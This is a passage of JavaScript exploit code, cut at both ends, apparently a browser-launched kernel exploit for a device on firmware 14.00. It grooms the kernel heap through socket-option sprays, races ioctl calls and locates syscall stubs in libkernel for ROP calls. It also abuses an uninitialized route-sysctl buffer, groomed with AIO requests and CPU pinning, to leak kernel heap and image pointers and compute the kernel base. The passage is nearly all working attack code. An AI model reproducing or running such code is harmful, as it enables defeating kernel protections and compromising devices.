sa.u8[2] = 0x13; sa.u8[3] = 0x37;
sa.u8[4] = 192; sa.u8[5] = 0; sa.u8[6] = 2; sa.u8[7] = 1;
u512Scratch = { opt: opt, sa: sa, data: data };
return u512Scratch;
};
const u512Opt = function (enable, len, mLo, mHi) {
const s = u512GetScratch(), opt = s.opt, sa = s.sa, data = s.data;
opt.u8.fill(0);
opt.dv.setUint32(0, enable ? 1 : 0, true);
if (!enable) return opt;
data.u8.fill(0);
const pat = [mLo & 0xff, (mLo >>> 8) & 0xff,
(mLo >>> 16) & 0xff, (mLo >>> 24) & 0xff,
mHi & 0xff, (mHi >>> 8) & 0xff,
(mHi >>> 16) & 0xff, (mHi >>> 24) & 0xff];
for (let i = 0; i < len; ++i) data.u8[i] = pat[i & 7];
put(opt.dv, 8, sa.addr); opt.dv.setUint32(16, 0x10, true);
put(opt.dv, 24, data.addr); opt.dv.setUint32(32, len, true);
return opt;
};
const u512Spray = function (len, mLo, mHi) {
len = len | 0;
if (len < 257 || len > 512)
return { error: "LEN-MUST-BE-257..512", len: len };
mLo = (mLo === undefined ? 0x41414141 : mLo) >>> 0;
mHi = (mHi === undefined ? 0x41414141 : mHi) >>> 0;
const opt = u512Opt(true, len, mLo, mHi);
let ok = 0, fail = 0, firstErrno = 0, errnoCaptured = false;
for (let i = 0; i < u512Socks.length; ++i) {
const rc = sc(SYS.setsockopt, u512Socks[i], 17, 128,
opt.addr, 0x28).i32;
if (rc === 0) { ok++; u512Live[i] = true; }
else {
fail++;
if (!errnoCaptured) {
errnoCaptured = true;
try {
const ep = callAddr(libkernelBase.add32(off.k__error));
firstErrno = p.read4(new int64(ep.lo, ep.hi)) | 0;
} catch (_) { firstErrno = -999; }
}
}
}
return { ok: ok, fail: fail, total: u512Socks.length,
firstErrno: firstErrno,
len: len, marker: [mLo, mHi] };
};
const u512Hole = function (start, step) {
start = Math.max(0, start | 0); step = Math.max(1, (step | 0) || 2);
const off = u512Opt(false, 0, 0, 0);
let freed = 0, fail = 0;
for (let i = start; i < u512Socks.length; i += step) {
if (!u512Live[i]) continue;
const rc = sc(SYS.setsockopt, u512Socks[i], 17, 128,
off.addr, 0x28).i32;
if (rc === 0) { freed++; u512Live[i] = false; } else fail++;
}
return { freed: freed, fail: fail, start: start, step: step };
};
const u512Close = function () {
let closed = 0, fail = 0;
for (let i = 0; i < u512Socks.length; ++i) {
if (sc(SYS.close, u512Socks[i]).i32 === 0) closed++;
else fail++;
}
u512Socks = []; u512Live = [];
if (fail) u512CleanupUncertain = true;
return { closed: closed, fail: fail,
cleanupUncertain: u512CleanupUncertain,
next: fail ? "OPEN-A-FRESH-PAGE" : "OK" };
};
const u512Status = function () {
let live = 0; for (let i = 0; i < u512Live.length; ++i) if (u512Live[i]) live++;
return { sockets: u512Socks.length, live: live,
cleanupUncertain: u512CleanupUncertain,
deviceProof: "DEVICE-CONFIRMED-2026-09-20",
primitive: "NORMAL-GROOM-NOT-UAF" };
};
const reclaimLeak = function (id, preSpin, mLo, mHi) {
if (!fireWorkerAsync) return "NO-WORKER";
if (!rSocks || !rSocks.length) return "NO-RSOCKS(call rOpen(256))";
mLo = (mLo === undefined ? 0x41414141 : mLo) >>> 0; mHi = (mHi === undefined ? 0x41414141 : mHi) >>> 0;
const dOp0 = alloc(0x58); dOp0.dv.setUint32(0, 0, true); dOp0.dv.setUint32(4, id >>> 0, true);
const dOp1 = alloc(0x58); dOp1.dv.setUint32(0, 1, true); dOp1.dv.setUint32(4, id >>> 0, true);
const t = fireWorkerAsync(SYS.ioctl, [dfd, 0xC0588212, dOp0.addr]);
for (let i = 0; i < (preSpin | 0); i++) sc(SYS.getpid);
const r1 = sc(SYS.ioctl, dfd, 0xC0588212, dOp1.addr).i32;
const nrec = rSpray(mLo, mHi);
return t.then(function () { return { op0: workerRet().i32, op1: r1, rec: nrec, l10: hx(dOp0.dv, 8), l18: hx(dOp0.dv, 16) }; });
};
const KL_CLASS = function (hi, lo) {
hi >>>= 0; lo >>>= 0;
if (hi === 0 && lo === 0) return "zero";
if (hi === 0xffffffff) {
if (lo === 0x00000000) return "sentinel(0,-1)";
if (lo === 0xffffffff) return "sentinel(-1,-1)";
return "IMAGE";
}
if ((hi >>> 16) === 0xffff) return "heap";
if (hi === 0 && lo < 0x10000) return "small";
if (hi < 0x100) return "user";
return "other";
};
const KL_Q = function (dv, at) {
return { lo: dv.getUint32(at, true) >>> 0,
hi: dv.getUint32(at + 4, true) >>> 0 };
};
const KL_HEX = function (q) {
return "0x" + q.hi.toString(16).padStart(8, "0")
+ q.lo.toString(16).padStart(8, "0");
};
const klStubCache = {};
const klScanRange = function (num, lo, hi) {
for (let o = lo; o < hi; o += 16) {
const v = p.read8(libkernelBase.add32(o));
if ((v.low & 0x00ffffff) !== 0xc0c748) continue;
if ((v.hi >>> 24) !== 0x49) continue;
if ((((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0) !== num) continue;
const a = libkernelBase.add32(o);
if (p.read1(a.add32(12)) !== 0x72) continue;
if (p.read1(a.add32(13)) !== 0x01) continue;
if (p.read1(a.add32(14)) !== 0xc3) continue;
return a;
}
return null;
};
const klFindStub = function (num) {
if (klStubCache[num] !== undefined) return klStubCache[num];
let found = klScanRange(num, 0x2b000, 0x2e000);
if (!found) found = klScanRange(num, 0x00000, 0x2b000);
if (!found) found = klScanRange(num, 0x2e000, 0x40000);
klStubCache[num] = found;
return found;
};
const routeLeak = function (opt) {
opt = opt || {};
const rounds = Math.max(1, Math.min(8, (opt.rounds | 0) || 1));
const aioN = opt.aioHeaders ? 5 : 0;
const fnSysctl = klFindStub(202);
const R = {
proof: "FW1400-RTSOCK-UNINITIALIZED-KERNEL-HEAP-DISCLOSURE",
fw: (typeof key === "string" ? key : (typeof fwKey === "string" ? fwKey : "?")),
mib: [4, 17, 0, 28, 1, 0],
rounds: rounds,
routeCalls: [], messages: 0,
heapLeaks: [], imageLeaks: [], bases: [],
groom: { kind: aioN ? "aio-head-array-malloc512" : "none",
headers: aioN, rounds: [] },
passed: false, imageAnchored: false,
destructiveWorkAttempted: false, raceAttempted: false
};
if (!fnSysctl || !G.POP_R9_RET) {
R.error = !fnSysctl ? "NO-__SYSCTL-STUB" : "NO-POP-R9";
return R;
}
const anchors = {};
if (aioN)
anchors[0x20] = { name: "aio-head+0x20:AIO-req-hd-lock",
rva: 0x798754 };
const names = alloc(0x40), lens = alloc(0x10), out = alloc(0x40000);
const aioReqs = aioN ? alloc(AIO_RW_REQ_SIZE * aioN) : null;
const aioIds = aioN ? alloc(aioN * 4) : null;
const aioErrs = aioN ? alloc(aioN * 4) : null;
const oid = R.mib;
names.u8.fill(0);
for (let i = 0; i < oid.length; ++i)
names.dv.setUint32(i * 4, oid[i] >>> 0, true);
if (aioN) {
aioReqs.u8.fill(0);
for (let i = 0; i < aioN; ++i) {
const at = i * AIO_RW_REQ_SIZE;
aioReqs.dv.setUint32(at + AIO_RW_REQ_NBYTE, 0, true);
aioReqs.dv.setInt32(at + AIO_RW_REQ_FD, -1, true);
}
}
const qhex = function (hi, lo) {
return "0x" + (hi >>> 0).toString(16).padStart(8, "0")
+ (lo >>> 0).toString(16).padStart(8, "0");
};
const seenHeap = {}, seenImage = {}, seenBase = {};
for (let round = 0; round < rounds; ++round) {
lens.u8.fill(0); out.u8.fill(0);
lens.dv.setUint32(0, 0x40000, true);
let ar = null, deleteRc = null;
if (aioN) {
aioIds.u8.fill(0); aioErrs.u8.fill(0);
const submitRc = sc(SYS.aio_submit_cmd,
AIO_CMD_READ | AIO_CMD_MULTI, aioReqs.addr, aioN,
AIO_PRIORITY_HIGH, aioIds.addr).i32;
const ids = [];
for (let i = 0; i < aioN; ++i)
ids.push(aioIds.dv.getUint32(i * 4, true) >>> 0);
aioErrs.u8.fill(0);
const cancelRc = sc(SYS.aio_multi_cancel,
aioIds.addr, aioN, aioErrs.addr).i32;
const cancelErr = [];
for (let i = 0; i < aioN; ++i)
cancelErr.push(aioErrs.dv.getUint32(i * 4, true) >>> 0);
aioErrs.u8.fill(0);
const pollRc = sc(SYS.aio_multi_poll,
aioIds.addr, aioN, aioErrs.addr).i32;
const pollErr = [];
for (let i = 0; i < aioN; ++i)
pollErr.push(aioErrs.dv.getUint32(i * 4, true) >>> 0);
aioErrs.u8.fill(0);
ar = { round: round, submitRc: submitRc, ids: ids,
cancelRc: cancelRc, cancelErr: cancelErr,
pollRc: pollRc, pollErr: pollErr };
deleteRc = sc(SYS.aio_multi_delete,
aioIds.addr, aioN, aioErrs.addr).i32;
}
const rc = callAddr(fnSysctl, names.addr, new int64(6, 0),
out.addr, lens.addr,
new int64(0, 0), new int64(0, 0)).i32;
if (ar) {
ar.deleteRc = deleteRc;
ar.deleteErr = [];
for (let i = 0; i < aioN; ++i)
ar.deleteErr.push(aioErrs.dv.getUint32(i * 4, true) >>> 0);
ar.routeWasNextSyscall = true;
ar.freed = deleteRc === 0 && ar.deleteErr.some(function (e) {
return e === 0;
});
R.groom.rounds.push(ar);
}
const got = lens.dv.getUint32(0, true) >>> 0;
const call = { round: round, rc: rc, bytes: got,
messages: 0, parseComplete: false };
R.routeCalls.push(call);
if (rc !== 0) continue;
let pos = 0, msg = 0;
while (pos + 0x10 <= got) {
const msglen = out.dv.getUint16(pos, true) >>> 0;
if (msglen < 0x10 || pos + msglen > got) break;
const type = out.u8[pos + 3] >>> 0;
const flags = out.dv.getUint32(pos + 8, true) >>> 0;
const lim = Math.min(msglen, 0x98);
for (let at = 0x10; at + 8 <= lim; at += 8) {
const lo = out.dv.getUint32(pos + at, true) >>> 0;
const hi = out.dv.getUint32(pos + at + 4, true) >>> 0;
const cls = KL_CLASS(hi, lo), raw = qhex(hi, lo);
const meta = { round: round, message: msg,
msglen: msglen, type: type,
flags: "0x" + flags.toString(16),
offset: "+0x" + at.toString(16), raw: raw };
if (cls === "heap" && !seenHeap[raw + ":" + at]) {
seenHeap[raw + ":" + at] = 1;
R.heapLeaks.push(meta);
}
if (cls === "IMAGE" && !seenImage[raw + ":" + at]) {
seenImage[raw + ":" + at] = 1;
R.imageLeaks.push(meta);
const a = anchors[at];
if (a) {
const borrow = lo < a.rva ? 1 : 0;
const baseLo = (lo - a.rva) >>> 0;
const baseHi = (hi - borrow) >>> 0;
const base = qhex(baseHi, baseLo);
const aligned = (baseLo & 0x3fff) === 0;
const bk = base + ":" + a.name;
if (!seenBase[bk]) {
seenBase[bk] = 1;
R.bases.push({ source: raw, anchor: a.name,
rva: "0x" + a.rva.toString(16),
base: base, aligned0x4000: aligned });
}
}
}
}
pos += msglen; msg++;
}
call.messages = msg;
call.parseComplete = pos === got;
R.messages += msg;
}
R.passed = R.heapLeaks.length > 0;
R.imageAnchored = R.bases.some(function (b) { return b.aligned0x4000; });
if (R.imageAnchored) R.passed = true;
mark(R.passed ? "ROUTE-KLEAK" : "ROUTE-KLEAK-FAILED",
"calls=" + rounds + " msgs=" + R.messages
+ " heap=" + R.heapLeaks.length
+ " image=" + R.imageLeaks.length
+ " aligned-bases=" + R.bases.filter(function (b) {
return b.aligned0x4000;
}).length
+ (aioN ? " aio-headers=" + aioN : ""));
return R;
};
const routeLeakProof = function () { return routeLeak({ rounds: 3 }); };
const routeAioImageAnchor = function (rounds) {
return routeLeak({ rounds: (rounds | 0) || 3, aioHeaders: 5 });
};
const routeAioMagazineAnchor = function (cycles = 257) {
const PROOF = "FW1400-AIO-MAGAZINE-ROUTE-IMAGE-ANCHOR";
const MIB = [4, 17, 0, 28, 1, 0];
const HEADERS = 5, ROUTE_CAP = 0x8000;
const ANCHOR_RVA = 0x798754;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const fw = (typeof key === "string" ? key
: (typeof fwKey === "string" ? fwKey : "?"));
const R = {
proof: PROOF, fw: fw, firmware: fw,
requestedCycles: cycles, headers: HEADERS,
mib: MIB.slice(), anchorRva: "0x798754",
routeCalls: 0, cyclesCompleted: 0,
passed: false, imageAnchored: false,
preflight: { rc: null, required: 0, cap: ROUTE_CAP },
control: {},
affinityGet: null, core: null, affinitySet: null,
affinityPinnedGet: null, affinityPinned: false,
affinityRestore: null, affinityBackGet: null,
affinityRestored: false,
zeroIds: 0, routeRc: null, bytes: 0,
messages: 0, rtmMessages: 0, parseComplete: false,
heapAt20: 0, imageAt20: 0, samplesAt20: [],
imageAll: [], imageAllDiffs: [],
candidateBases: [],
aio: {
submitCalls: 0, cancelCalls: 0,
pollCalls: 0, deleteCalls: 0,
submitFailures: 0, cancelFailures: 0,
pollFailures: 0, deleteFailures: 0,
deleteResultNonzero: 0,
cancelStates: {}, pollStates: {},
lastIds: [0, 0, 0, 0, 0],
lastCancel: [0, 0, 0, 0, 0],
lastPoll: [0, 0, 0, 0, 0],
lastDelete: [0, 0, 0, 0, 0],
firstFailure: { cycle: null, operation: null, rc: null }
},
synchronous: true, currentThreadOnly: true,
allBuffersAllocatedBeforePin: false,
destructiveWorkAttempted: false,
kernelWriteAttempted: false, raceAttempted: false
};
if (fwk !== "14.00") {
R.stage = "fw14.00-only";
return R;
}
if (typeof cycles !== "number" || !Number.isFinite(cycles)
|| (cycles | 0) !== cycles || cycles < 1
|| cycles > 0x4000) {
R.stage = "cycles";
return R;
}
const gp = klFindStub(SYS.getpid);
const knownGp = stubAddr.get(SYS.getpid);
const pidViaChain = sc(SYS.getpid).i32;
let pidViaScan = -1;
try { if (gp) pidViaScan = callAddr(gp).i32; }
catch (_) { pidViaScan = -2; }
R.control = {
scannedGetpidStub: gp ? String(gp) : null,
chainGetpidStub: knownGp ? String(knownGp) : null,
addressesAgree: !!(gp && knownGp && sameI64(gp, knownGp)),
pidViaScannedStub: pidViaScan,
pidViaChain: pidViaChain,
passed: !!(gp && knownGp && sameI64(gp, knownGp))
&& pidViaScan === pidViaChain && pidViaChain > 0
};
if (!R.control.passed) {
R.stage = "getpid-positive-control";
return R;
}
const fnSysctl = klFindStub(202);
if (!fnSysctl || !G.POP_R9_RET) {
R.stage = !fnSysctl ? "__sysctl-stub" : "pop-r9";
return R;
}
const names = alloc(0x20), lens = alloc(0x10);
names.u8.fill(0); lens.u8.fill(0);
for (let i = 0; i < MIB.length; i++)
names.dv.setUint32(i * 4, MIB[i] >>> 0, true);
const six = new int64(MIB.length, 0);
const nil = new int64(0, 0);
try {
R.preflight.rc = callAddr(fnSysctl, names.addr, six,
nil, lens.addr, nil, nil).i32;
} catch (e) {
R.preflight.rc = -999;
R.error = (e && e.message) ? e.message : String(e);
}
R.preflight.required = lens.dv.getUint32(0, true) >>> 0;
R.preflight.requiredHigh = lens.dv.getUint32(4, true) >>> 0;
if (R.preflight.rc !== 0 || R.preflight.required === 0
|| R.preflight.requiredHigh !== 0
|| R.preflight.required > ROUTE_CAP) {
R.stage = "route-preflight";
return R;
}
const out = alloc(ROUTE_CAP);
const aioReqs = alloc(AIO_RW_REQ_SIZE * HEADERS);
const aioIds = alloc(HEADERS * 4);
const aioErrs = alloc(HEADERS * 4);
const savedMask = alloc(0x10), oneMask = alloc(0x10);
const pinnedMask = alloc(0x10), restoredMask = alloc(0x10);
[out, aioReqs, aioIds, aioErrs, savedMask, oneMask,
pinnedMask, restoredMask].forEach(function (b) {
b.u8.fill(0);
});
for (let i = 0; i < HEADERS; i++) {
const at = i * AIO_RW_REQ_SIZE;
aioReqs.dv.setUint32(at + AIO_RW_REQ_NBYTE, 0, true);
aioReqs.dv.setInt32(at + AIO_RW_REQ_FD, -1, true);
}
lens.u8.fill(0);
lens.dv.setUint32(0, ROUTE_CAP, true);
R.allBuffersAllocatedBeforePin = true;
const maskEqual = function (a, b) {
for (let i = 0; i < 0x10; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const maskHex = function (b) {
let s = "";
for (let i = 0; i < 0x10; i++)
s += b.u8[i].toString(16).padStart(2, "0");
return s;
};
const noteFailure = function (cycle, operation, rc) {
if (R.aio.firstFailure.cycle === null) {
R.aio.firstFailure.cycle = cycle;
R.aio.firstFailure.operation = operation;
R.aio.firstFailure.rc = rc;
}
};
const bump = function (hist, value) {
const k = String(value >>> 0);
hist[k] = (hist[k] || 0) + 1;
};
const setAffinity = function (src) {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
};
const getAffinity = function (dst) {
dst.u8.fill(0);
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
};
let savedValid = false, pinAttempted = false;
try {
R.stage = "save-affinity";
R.affinityGet = getAffinity(savedMask);
if (R.affinityGet !== 0) throw new Error("get-affinity");
savedValid = true;
for (let core = 127; core >= 0; core--) {
if (savedMask.u8[core >>> 3] & (1 << (core & 7))) {
R.core = core;
break;
}
}
if (R.core === null) throw new Error("empty-affinity");
oneMask.u8[R.core >>> 3] = 1 << (R.core & 7);
R.stage = "pin-affinity";
pinAttempted = true;
R.affinitySet = setAffinity(oneMask);
R.affinityPinnedGet = getAffinity(pinnedMask);
R.affinityPinned = R.affinitySet === 0
&& R.affinityPinnedGet === 0
&& maskEqual(oneMask, pinnedMask);
if (!R.affinityPinned)
throw new Error("pin-affinity-readback");
R.stage = "aio-magazine-wash";
for (let cycle = 0; cycle < cycles; cycle++) {
let cycleZeroIds = 0, cycleDeleteBad = 0;
aioIds.u8.fill(0); aioErrs.u8.fill(0);
R.aio.submitCalls++;
const submitRc = sc(SYS.aio_submit_cmd,
AIO_CMD_READ | AIO_CMD_MULTI, aioReqs.addr,
HEADERS, AIO_PRIORITY_HIGH, aioIds.addr).i32;
if (submitRc !== 0) {
R.aio.submitFailures++;
noteFailure(cycle, "submit", submitRc);
}
for (let i = 0; i < HEADERS; i++) {
const id = aioIds.dv.getUint32(i * 4, true) >>> 0;
R.aio.lastIds[i] = id;
if (id === 0) { R.zeroIds++; cycleZeroIds++; }
}
aioErrs.u8.fill(0);
R.aio.cancelCalls++;
const cancelRc = sc(SYS.aio_multi_cancel,
aioIds.addr, HEADERS, aioErrs.addr).i32;
if (cancelRc !== 0) {
R.aio.cancelFailures++;
noteFailure(cycle, "cancel", cancelRc);
}
for (let i = 0; i < HEADERS; i++) {
const state = aioErrs.dv.getUint32(i * 4, true) >>> 0;
R.aio.lastCancel[i] = state;
bump(R.aio.cancelStates, state);
}
aioErrs.u8.fill(0);
R.aio.pollCalls++;
const pollRc = sc(SYS.aio_multi_poll,
aioIds.addr, HEADERS, aioErrs.addr).i32;
if (pollRc !== 0) {
R.aio.pollFailures++;
noteFailure(cycle, "poll", pollRc);
}
for (let i = 0; i < HEADERS; i++) {
const state = aioErrs.dv.getUint32(i * 4, true) >>> 0;
R.aio.lastPoll[i] = state;
bump(R.aio.pollStates, state);
}
aioErrs.u8.fill(0);
R.aio.deleteCalls++;
const deleteRc = sc(SYS.aio_multi_delete,
aioIds.addr, HEADERS, aioErrs.addr).i32;
if (deleteRc !== 0) {
R.aio.deleteFailures++;
noteFailure(cycle, "delete", deleteRc);
}
for (let i = 0; i < HEADERS; i++) {
const result = aioErrs.dv.getUint32(i * 4, true) >>> 0;
R.aio.lastDelete[i] = result;
if (result !== 0) {
R.aio.deleteResultNonzero++;
cycleDeleteBad++;
}
}
R.cyclesCompleted++;
if (submitRc !== 0 || cancelRc !== 0
|| pollRc !== 0 || deleteRc !== 0
|| cycleZeroIds !== 0
|| cycleDeleteBad !== 0) {
if (R.aio.firstFailure.cycle === null)
noteFailure(cycle,
cycleZeroIds ? "zero-id"
: "delete-result", cycleZeroIds
|| cycleDeleteBad);
break;
}
}
if (R.cyclesCompleted !== cycles
|| R.aio.firstFailure.cycle !== null
|| R.zeroIds !== 0
|| R.aio.deleteResultNonzero !== 0)
throw new Error("aio-lifecycle");
R.stage = "route-dump";
R.routeCalls++;
R.routeRc = callAddr(fnSysctl, names.addr, six,
out.addr, lens.addr, nil, nil).i32;
R.bytes = lens.dv.getUint32(0, true) >>> 0;
} catch (e) {
R.error = (e && e.message) ? e.message : String(e);
} finally {
if (savedValid && pinAttempted) {
try { R.affinityRestore = setAffinity(savedMask); }
catch (_) { R.affinityRestore = -999; }
try { R.affinityBackGet = getAffinity(restoredMask); }
catch (_) { R.affinityBackGet = -999; }
R.affinityRestored = R.affinityRestore === 0
&& R.affinityBackGet === 0
&& maskEqual(savedMask, restoredMask);
}
}
R.affinityBefore = savedValid ? maskHex(savedMask) : null;
R.affinityPinnedMask = R.affinityPinned
? maskHex(pinnedMask) : null;
R.affinityAfter = R.affinityBackGet === 0
? maskHex(restoredMask) : null;
if (R.routeRc === 0 && R.bytes <= ROUTE_CAP) {
const bases = {};
let pos = 0;
while (pos + 0x10 <= R.bytes) {
const msglen = out.dv.getUint16(pos, true) >>> 0;
if (msglen < 0x10 || pos + msglen > R.bytes) break;
const type = out.u8[pos + 3] >>> 0;
const sample = {
message: R.messages, msglen: msglen, type: type
};
R.messages++;
if (type === 4) {
R.rtmMessages++;
if (msglen >= 0x28) {
const lo = out.dv.getUint32(pos + 0x20, true) >>> 0;
const hi = out.dv.getUint32(pos + 0x24, true) >>> 0;
const cls = KL_CLASS(hi, lo);
sample.raw = KL_HEX({ hi: hi, lo: lo });
sample.classification = cls;
if (cls === "heap") R.heapAt20++;
if (cls === "IMAGE") {
R.imageAt20++;
const borrow = lo < ANCHOR_RVA ? 1 : 0;
const baseLo = (lo - ANCHOR_RVA) >>> 0;
const baseHi = (hi - borrow) >>> 0;
const base = KL_HEX({ hi: baseHi, lo: baseLo });
sample.base = base;
sample.baseCanonical = KL_CLASS(baseHi, baseLo)
=== "IMAGE";
sample.aligned0x4000 = (baseLo & 0x3fff) === 0;
if (sample.baseCanonical
&& sample.aligned0x4000) {
if (!bases[base]) bases[base] = 0;
bases[base]++;
}
}
} else {
sample.error = "rtm-shorter-than-0x28";
}
R.samplesAt20.push(sample);
for (let o2 = 0x08; o2 + 8 <= msglen; o2 += 8) {
if (o2 === 0x20) continue;
const l2 = out.dv.getUint32(pos + o2, true) >>> 0;
const h2 = out.dv.getUint32(pos + o2 + 4, true) >>> 0;
if (KL_CLASS(h2, l2) !== "IMAGE") continue;
R.imageAll.push({
message: sample.message,
off: "+0x" + o2.toString(16),
raw: KL_HEX({ hi: h2, lo: l2 })
});
}
}
pos += msglen;
}
R.parseComplete = pos === R.bytes;
(function () {
const seen = {}, uniq = [];
for (let i = 0; i < R.imageAll.length; i++) {
const v = R.imageAll[i].raw;
if (!seen[v]) { seen[v] = R.imageAll[i].off; uniq.push(v); }
}
R.imageAllUnique = uniq.map(function (v) {
return { raw: v, firstOff: seen[v] };
});
for (let a = 0; a < uniq.length; a++)
for (let b = a + 1; b < uniq.length; b++) {
const x = parseInt(uniq[a].slice(-8), 16) >>> 0;
const y = parseInt(uniq[b].slice(-8), 16) >>> 0;
R.imageAllDiffs.push({
a: uniq[a], b: uniq[b],
diff: "0x" + Math.abs(x - y).toString(16)
});
}
})();
Object.keys(bases).sort().forEach(function (base) {
R.candidateBases.push({ base: base, hits: bases[base] });
});
}
const aioClean = R.cyclesCompleted === cycles
&& R.aio.submitCalls === cycles
&& R.aio.cancelCalls === cycles
&& R.aio.pollCalls === cycles
&& R.aio.deleteCalls === cycles
&& R.aio.submitFailures === 0
&& R.aio.cancelFailures === 0
&& R.aio.pollFailures === 0
&& R.aio.deleteFailures === 0
&& R.aio.deleteResultNonzero === 0
&& R.zeroIds === 0;
R.imageAnchored = R.routeCalls === 1 && R.routeRc === 0
&& R.parseComplete && R.messages > 0
&& R.rtmMessages === R.messages
&& R.imageAt20 === R.rtmMessages
&& R.candidateBases.length === 1
&& R.candidateBases[0].hits === R.rtmMessages;
R.passed = R.control.passed && R.preflight.rc === 0
&& R.allBuffersAllocatedBeforePin && R.affinityPinned
&& aioClean && R.imageAnchored && R.affinityRestored;
if (R.passed) {
R.stage = "proved";
R.base = R.candidateBases[0].base;
R.rawAt20 = R.samplesAt20[0].raw;
} else if (!R.error) {
R.stage = R.affinityRestored ? "evidence-gate"
: "restore-affinity";
}
return R;
};
const kleakSweep = function (opt) {
opt = opt || {};
const ROUNDS = opt.rounds || 1;
const SHOW = opt.show === undefined ? 24 : opt.show;
const R = {
proof: "KLEAK-SYSCTL-SWEEP",
fw: (typeof key === "string" ? key : (typeof fwKey === "string" ? fwKey : "?")),
passed: false,
control: {},
allowlist: [],
offsets: [],
candidates: [],
stats: { attempts: 0, successes: 0, failures: 0,
uniqueLeaks: 0, derivedBases: 0, consistency: null },
destructiveWorkAttempted: false
};
const uniq = {}, perRound = [];
const gp = klFindStub(20);
const known = stubAddr.get(SYS.getpid);
const livePid = sc(SYS.getpid).i32;
let viaScan = -1;
try { if (gp) viaScan = callAddr(gp).i32; } catch (e) { viaScan = -2; }
R.control = {
scannedGetpidStub: gp ? String(gp) : null,
chainGetpidStub: known ? String(known) : null,
addressesAgree: !!(gp && known && sameI64(gp, known)),
pidViaScannedStub: viaScan,
pidViaChain: livePid,
pidsAgree: viaScan === livePid && livePid > 0
};
if (!R.control.addressesAgree || !R.control.pidsAgree) {
mark("KLEAK-FAILED", "positive control failed: scan=" + R.control.scannedGetpidStub
+ " chain=" + R.control.chainGetpidStub + " pid " + viaScan + " vs " + livePid
+ " -- no sysctl is issued through an unvalidated scan");
return R;
}
mark("KLEAK-SOURCE", "stub scan validated against getpid: " + gp
+ " returns pid " + viaScan);
const fnSysctl = klFindStub(202);
if (!fnSysctl) {
mark("KLEAK-FAILED", "no genuine __sysctl(202) stub in libkernel_web");
return R;
}
if (!G.POP_R9_RET) {
mark("KLEAK-FAILED", "__sysctl needs 6 register args and POP_R9_RET "
+ "is absent from the gadget table");
return R;
}
const errorFn = libkernelBase.add32(off.k__error);
const klErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const nameBuf = alloc(0x40);
const lenBuf = alloc(0x10);
const outBuf = alloc(0x20000);
const klSysctl = function (oids, cap) {
nameBuf.u8.fill(0);
for (let i = 0; i < oids.length; ++i)
nameBuf.dv.setUint32(i * 4, oids[i] >>> 0, true);
lenBuf.u8.fill(0);
put(lenBuf.dv, 0, cap);
outBuf.u8.fill(0);
R.stats.attempts++;
const rc = callAddr(fnSysctl, nameBuf.addr, new int64(oids.length, 0),
outBuf.addr, lenBuf.addr,
new int64(0, 0), new int64(0, 0)).i32;
const got = lenBuf.dv.getUint32(0, true) >>> 0;
if (rc !== 0) { R.stats.failures++; return { rc: rc, errno: klErrno(), len: 0 }; }
R.stats.successes++;
return { rc: 0, errno: 0, len: got };
};
const PROBE_OIDS = [
["kern.ostype",        [1, 1]],
["kern.osrelease",     [1, 2]],
["kern.version",       [1, 4]],
["kern.maxproc",       [1, 6]],
["kern.hostname",      [1, 10]],
["kern.file",          [1, 15]],
["kern.proc.all",      [1, 14, 0]],
["kern.usrstack",      [1, 33]],
["kern.arandom",       [1, 37]],
["hw.machine",         [6, 1]],
["hw.model",           [6, 2]],
["hw.ncpu",            [6, 3]],
["hw.pagesize",        [6, 7]],
["vm.zone_stats",      [2, 787]],
["machdep.tsc_freq",   [7, 24]]
];
for (let i = 0; i < PROBE_OIDS.length; ++i) {
const nm = PROBE_OIDS[i][0], oid = PROBE_OIDS[i][1];
let r;
try { r = klSysctl(oid, 0x20000); }
catch (e) { r = { rc: -99, errno: -1, len: 0 }; }
R.allowlist.push({ name: nm, oid: oid.join("."),
rc: r.rc, errno: r.errno, len: r.len });
}
mark("KLEAK-SOURCE", "sysctl allowlist on " + R.fw + ": "
+ R.allowlist.filter(function (a) { return a.rc === 0; })
.map(function (a) { return a.name + "(" + a.len + ")"; })
.join(" ")
+ "   refused: "
+ R.allowlist.filter(function (a) { return a.rc !== 0; })
.map(function (a) { return a.name + "=" + a.errno; })
.join(" "));
for (let round = 0; round < ROUNDS; ++round) {
const got = klSysctl([1, 14, 0], 0x20000);
if (got.rc !== 0) {
mark("KLEAK-FAILED", "kern.proc.all rc=" + got.rc
+ " errno=" + got.errno);
return R;
}
const stride = outBuf.dv.getUint32(0, true) >>> 0;
const nrec = stride ? Math.floor(got.len / stride) : 0;
let strideOk = stride >= 0x100 && stride <= 0x1000 && nrec >= 1
&& nrec * stride === got.len;
for (let i = 0; i < nrec && strideOk; ++i)
if ((outBuf.dv.getUint32(i * stride, true) >>> 0) !== stride)
strideOk = false;
if (round === 0) {
R.records = nrec;
R.structsize = stride;
R.strideControlPassed = strideOk;
mark(strideOk ? "KLEAK-VALIDATE" : "KLEAK-FAILED",
"kern.proc.all " + got.len + " bytes, ki_structsize=0x"
+ stride.toString(16) + " x " + nrec + " records, "
+ (strideOk ? "every record agrees"
: "RECORDS DO NOT TILE -- offsets below "
+ "would be read from the wrong struct"));
}
if (!strideOk) return R;
const tally = {};
for (let o = 0; o + 8 <= stride; o += 4) {
const t = { off: o, cls: {}, values: {}, distinct: 0 };
for (let i = 0; i < nrec; ++i) {
const q = KL_Q(outBuf.dv, i * stride + o);
const c = KL_CLASS(q.hi, q.lo);
t.cls[c] = (t.cls[c] || 0) + 1;
const h = KL_HEX(q);
if (!t.values[h]) { t.values[h] = 0; t.distinct++; }
t.values[h]++;
}
tally[o] = t;
}
perRound.push(tally);
if (round === 0) {
for (const o in tally) {
const t = tally[o];
const img = t.cls["IMAGE"] || 0;
const hp = t.cls["heap"] || 0;
const maybe = t.cls["image?"] || 0;
if (!img && !hp && !maybe) continue;
const sample = Object.keys(t.values).slice(0, 3);
R.offsets.push({ off: "+0x" + (+o).toString(16),
IMAGE: img, heap: hp, imageQ: maybe,
distinct: t.distinct, sample: sample });
if (img || maybe) {
for (const v in t.values) {
const q = { hi: parseInt(v.slice(2, 10), 16),
lo: parseInt(v.slice(10), 16) };
